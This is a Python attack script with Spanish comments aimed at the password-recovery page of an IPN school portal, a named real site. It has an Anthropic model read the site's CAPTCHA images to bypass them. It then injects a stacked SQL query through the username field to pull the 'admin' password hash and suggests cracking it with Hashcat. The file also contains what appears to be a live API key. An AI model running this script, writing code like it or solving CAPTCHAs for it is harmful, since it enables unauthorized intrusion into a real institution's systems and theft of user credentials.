import requests
import time
import re
import base64
import anthropic
from anthropic.types import TextBlock
from bs4 import BeautifulSoup, Tag
from typing import Literal
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ================= CONFIGURACIÓN =================
ANTHROPIC_API_KEY = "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"  # Tu API Key
URL = "https://www.saes.cecyt9.ipn.mx/SendEmail/RecuperaPass.aspx"

# Usuario del que queremos extraer el hash (puede ser 'admin', una boleta, etc.)
TARGET_USER = "admin"
# =================================================

client = anthropic.Anthropic(api_key=ANTHROPIC_API_KEY)

MediaType = Literal["image/jpeg", "image/png", "image/gif", "image/webp"]


def detect_media_type(data: bytes) -> MediaType:
    if data.startswith(b"\xff\xd8\xff"):
        return "image/jpeg"
    if data.startswith(b"\x89PNG\r\n\x1a\n"):
        return "image/png"
    if data.startswith(b"GIF87a") or data.startswith(b"GIF89a"):
        return "image/gif"
    if data.startswith(b"RIFF") and data[8:12] == b"WEBP":
        return "image/webp"
    return "image/jpeg"


def get_captcha_claude(session, soup):
    vcid_input = soup.find(
        "input",
        {"id": "LBD_VCID_c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha"},
    )
    if not isinstance(vcid_input, Tag):
        return None, None

    vcid = vcid_input.get("value")
    if not vcid:
        return None, None

    img_url = f"https://www.saes.cecyt9.ipn.mx/BotDetectCaptcha.ashx?get=image&c=c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha&t={vcid}"
    img_res = session.get(img_url)

    img_bytes = img_res.content
    media_type = detect_media_type(img_bytes)
    img_base64 = base64.b64encode(img_bytes).decode("utf-8")

    prompt = "Extract exactly the 3 or 4 alphanumeric characters from this CAPTCHA image. Return ONLY the characters, no extra text, no spaces."

    try:
        response = client.messages.create(
            model="claude-sonnet-4-6",
            max_tokens=10,
            messages=[
                {
                    "role": "user",
                    "content": [
                        {
                            "type": "image",
                            "source": {
                                "type": "base64",
                                "media_type": media_type,
                                "data": img_base64,
                            },
                        },
                        {"type": "text", "text": prompt},
                    ],
                }
            ],
        )

        text_block = next(
            (block for block in response.content if isinstance(block, TextBlock)), None
        )
        if not text_block:
            return vcid, None

        captcha_text = text_block.text.strip()
        captcha_text = re.sub(r"[^a-zA-Z0-9]", "", captcha_text)

        return (vcid, captcha_text) if len(captcha_text) >= 3 else (vcid, None)

    except anthropic.APIError as e:
        print(f"[-] Error de API Anthropic: {e}")
        time.sleep(2)
        return vcid, None
    except Exception:
        return vcid, None


def execute_extraction():
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"})

    print(f"[*] Iniciando extracción de Hash para el usuario: '{TARGET_USER}'")

    while True:
        try:
            res = session.get(URL, verify=False, timeout=10)
            soup = BeautifulSoup(res.text, "html.parser")

            vs_input = soup.find("input", {"id": "__VIEWSTATE"})
            ev_input = soup.find("input", {"id": "__EVENTVALIDATION"})

            if not isinstance(vs_input, Tag) or not isinstance(ev_input, Tag):
                continue

            viewstate = vs_input.get("value")
            eventvalidation = ev_input.get("value")

            vcid, captcha_text = get_captcha_claude(session, soup)
            if not captcha_text:
                print("[-] Falló el captcha, reintentando...")
                continue

            print(f"[*] Claude leyó el captcha: {captcha_text}")

            # PAYLOAD MODIFICADO: SELECT en lugar de UPDATE
            # La primera columna (E_MAIL_PERSONAL) es la que se imprime en pantalla
            payload = (
                f"2025090059'; "
                f"SELECT TOP 1 Password AS E_MAIL_PERSONAL, 'a' AS NOMBRE "
                f"FROM Usuarios WHERE Usuario = '{TARGET_USER}';--"
            )

            data = {
                "__EVENTTARGET": "",
                "__EVENTARGUMENT": "",
                "__VIEWSTATE": viewstate,
                "__VIEWSTATEGENERATOR": "B6DB4BEE",
                "__EVENTVALIDATION": eventvalidation,
                "ctl00$mainCopy$Txt_usuario": payload,
                "ctl00$mainCopy$CaptchaCodeTextBox_Recupera": captcha_text,
                "LBD_VCID_c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha": vcid,
                "LBD_BackWorkaround_c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha": "0",
                "ctl00$mainCopy$sndmail": "Enviar Correo",
            }

            res = session.post(URL, data=data, verify=False, timeout=15)

            print(f"[*] Respuesta HTTP: {res.status_code}")

            # Buscamos el hash en la respuesta
            if "Correo enviado correctamente a:" in res.text:
                # Extraemos lo que está después de los dos puntos
                match = re.search(
                    r"Correo enviado correctamente a:\s*(.*?)</font>",
                    res.text,
                    re.IGNORECASE,
                )
                if match:
                    hash_extraido = match.group(1).strip()
                    print("\n" + "=" * 50)
                    print(f"[+] ¡HASH EXTRAÍDO CON ÉXITO!")
                    print(f"[+] Usuario: {TARGET_USER}")
                    print(f"[+] Hash: {hash_extraido}")
                    print("=" * 50)
                    print(
                        "\n[*] Ahora puedes intentar crackearlo con Hashcat (-m 9500)."
                    )
                    break
                else:
                    print(
                        "[-] Se envió el correo, pero no se pudo parsear el hash. Revisa el HTML manualmente."
                    )
                    break
            elif "Captcha incorrecto" in res.text:
                print("[-] Captcha incorrecto. Reintentando...")
                continue
            else:
                print(
                    "[-] Respuesta inesperada. El usuario no existe o el WAF bloqueó el payload."
                )
                break

        except requests.exceptions.RequestException as e:
            print(f"[-] Error de red: {e}")
            time.sleep(3)
            continue


if __name__ == "__main__":
    execute_extraction()
